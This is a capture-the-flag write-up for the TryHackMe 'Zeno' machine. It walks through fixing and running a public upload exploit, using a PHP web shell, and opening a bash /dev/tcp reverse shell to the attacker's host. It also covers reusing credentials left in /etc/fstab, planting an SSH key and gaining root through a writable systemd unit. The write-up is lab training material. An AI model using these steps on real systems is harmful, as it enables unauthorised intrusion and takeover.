# Zeno - TryHackMe

Linux machine (CentOS 7) running SSH and a PHP web application on a non-standard port. The
path runs through an unauthenticated file upload in Restaurant Management System, a public
exploit that needs fixing before it runs, CIFS credentials left in a commented line of
`/etc/fstab` and reused by `edward`, and a world-writable systemd service running as root,
triggered through a sudo rule that only allows a reboot.

Target: `10.66.137.204`, attacker machine: `10.66.113.205`

The room was completed over several sessions and the target IP changed on every restart.
The commands below all use the IPs from the session where the exploit was run.

---

## Reconnaissance

```bash
nmap -p- -sV -sC -oN zeno.nmap 10.66.137.204
```

| Service | Port | Notes |
|---|---|---|
| SSH (OpenSSH 7.4) | 22 | Access as `edward` later in the chain |
| HTTP (Apache 2.4.6 CentOS, PHP 5.4.16) | 12340 | PHP web application |

Port 12340 only shows up with a full port scan.

---

## Enumeration

### Web Application

```bash
gobuster dir -u http://10.66.137.204:12340 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
```

`/rms` does not show up with `common.txt`, only with the medium list. It hosts a site called
"Pathfinder Hotel", with a user area (login, registration, password reset) and an admin
login at `/rms/admin/login-form.php`.

The page title only gives the name of the hotel. The name of the software is in the source
of the home page, line 26:

```html
<h1><center>Welcome To Pathfinder Hotel Restaurant Management System!</center></h1>
```

"Restaurant Management System" is a free PHP project published on SourceCodester.

### JavaScript

The validation scripts list the application endpoints. In `admin/validation/admin.js`, the
functions `specialsValidate` and `foodsValidate` check a field called `photo`, which means
the admin panel has forms that upload images.

---

## Vulnerability Discovery

```bash
searchsploit "restaurant management system"
```

```
Restaurant Management System 1.0 - Remote Code Execution | php/webapps/47520.py
```

```bash
searchsploit -m php/webapps/47520.py
```

The exploit sends a single multipart POST to `admin/foods-exec.php` with a PHP file in the
`photo` field. The page does not check the session, the file extension or the content type,
and saves the file in `/rms/images/`. The target page and the field name match what was
found in `admin.js`.

---

## Exploitation

### Fixing the exploit

The script does not run as downloaded. With the help of an AI assistant, these changes were
made before launching it:

- The `User-Agent` string, the `Content-Type` header with the multipart boundary and the
  final `print` were each broken across two lines, which is a syntax error in Python. Each
  one was joined back on a single line, keeping the boundary identical to the one used in
  the body.
- The hardcoded `Content-Length: 327` header was removed, so that `requests` calculates the
  length of the body.
- The `proxies={"http":"http://127.0.0.1:8080"}` argument of `requests.post` was removed.
  It routes the request through a local Burp instance, and without Burp the request fails.
  Removing it also dropped the closing parenthesis of the call, which had to be put back:

```bash
sed -i 's/data=data$/data=data)/' 47520.py
python3 -m py_compile 47520.py
```

`py_compile` checks the syntax without running the script, and returns no output once the
file is valid.

### Web shell

```bash
python3 47520.py http://10.66.137.204:12340/rms/
```

```
[+] Restaurant Management System Exploit, Uploading Shell
[+] Shell Uploaded. Please check the URL : http://10.66.137.204:12340/rms/images/reverse-shell.php
```

The uploaded file is a small PHP web shell that runs the value of the `cmd` GET parameter:

```bash
curl "http://10.66.137.204:12340/rms/images/reverse-shell.php?cmd=id"
```

```
uid=48(apache) gid=48(apache) groups=48(apache) context=system_u:system_r:httpd_t:s0
```

### Reverse shell

Listener on the attacker machine:

```bash
nc -lvnp 4444
```

Reverse shell sent through the web shell. `--data-urlencode` encodes spaces and `&` so they
don't break the URL:

```bash
curl -G "http://10.66.137.204:12340/rms/images/reverse-shell.php" --data-urlencode "cmd=bash -c 'bash -i >& /dev/tcp/10.66.113.205/4444 0>&1'"
```

Shell as `apache` in `/var/www/html/rms/images`, stabilized with:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
```

---

## Privilege Escalation

### apache to edward

The only user in `/home` is `edward`. `user.txt` in his home is owned by `root:edward` with
mode `-rw-r-----`, so `apache` cannot read it. Searching for files owned by `edward`:

```bash
find / -user edward 2>/dev/null | grep -v proc
```

```
/var/spool/mail/zeno
/var/spool/mail/edward
/home/edward/.ssh/authorized_keys
/mnt/secret-share
```

`/mnt/secret-share` is a mount point, but nothing is mounted there (`mount | grep -i secret`
returns nothing). Mount points are configured in `/etc/fstab`:

```bash
cat /etc/fstab
```

The file contains a commented line that used to mount the CIFS share
`//10.10.10.10/secret-share` on `/mnt/secret-share`, with `username=zeno` and the password
in clear text. The line is not active, but the credentials are still readable. The same
password works for `edward`:

```bash
su edward
id
```

Shell as `edward`, and the user flag in `/home/edward/user.txt`.

### SSH access

`/home/edward/.ssh/authorized_keys` is empty and writable by `edward`. A key generated on the
attacker machine gives a stable SSH session, which is needed later because the chain goes
through a reboot:

```bash
# attacker machine
ssh-keygen -t ed25519 -f ~/.ssh/zeno -N ""
cat ~/.ssh/zeno.pub
```

The content of `zeno.pub` is appended to `/home/edward/.ssh/authorized_keys` with `echo`
from the `edward` shell, then:

```bash
ssh -i ~/.ssh/zeno edward@10.66.137.204
```

### edward to root

```bash
sudo -l
```

```
(ALL) NOPASSWD: /usr/sbin/reboot
```

`edward` can reboot the machine as root. Cron jobs belong to root and are not writable, and
the SUID binaries and capabilities are the standard ones for CentOS 7. What remains is
something that starts at boot and that `edward` can modify:

```bash
ls -la /etc/systemd/system/
```

Among the standard units there is `zeno-monitoring.service`, with permissions `-rw-rw-rw-`:
the unit file is writable by everyone. It runs `ExecStart=/root/zeno-monitoring.py` with
`User=root`, and it has `WantedBy=multi-user.target` with a link in
`multi-user.target.wants`, so it starts at every boot. `edward` cannot restart the service
directly, but a reboot makes systemd read the unit file again.

`ExecStart` is changed to set the SUID bit on bash:

```
ExecStart=/usr/bin/chmod +s /bin/bash
```

Saving with `vi` fails with `E509: Cannot create backup file`, because the file is writable
but `/etc/systemd/system/` is not. Editing the file with `sed` avoids the backup file.

```bash
sudo /usr/sbin/reboot
```

After reconnecting over SSH:

```bash
ls -la /bin/bash
```

The permissions are now `-rwsr-sr-x`, with the SUID bit set.

```bash
bash -p
id
```

`-p` is required: without it, bash drops the effective UID back to the real user at startup
and the shell stays `edward`. With `-p` the effective UID is `0(root)`, and the root flag is
in `/root/root.txt`.

---

## Key Takeaways

- The page title only showed the hotel name. The software name was in the `h1` of the home
  page, and that name was what found exploit 47520 with searchsploit.
- `admin/foods-exec.php` processes uploads without checking the session, so the admin panel
  upload works without logging in.
- The Exploit-DB script needed fixes before running: broken strings, a hardcoded
  `Content-Length` and a proxy pointing to Burp.
- A commented line in `/etc/fstab` still held CIFS credentials, and the password was reused
  by `edward`.
- A world-writable systemd unit running as root, combined with a sudo rule that only allows
  `reboot`, was enough to get root.

---

## Disclaimer

This lab was completed in a controlled environment provided by TryHackMe. All actions were
performed strictly for educational purposes.
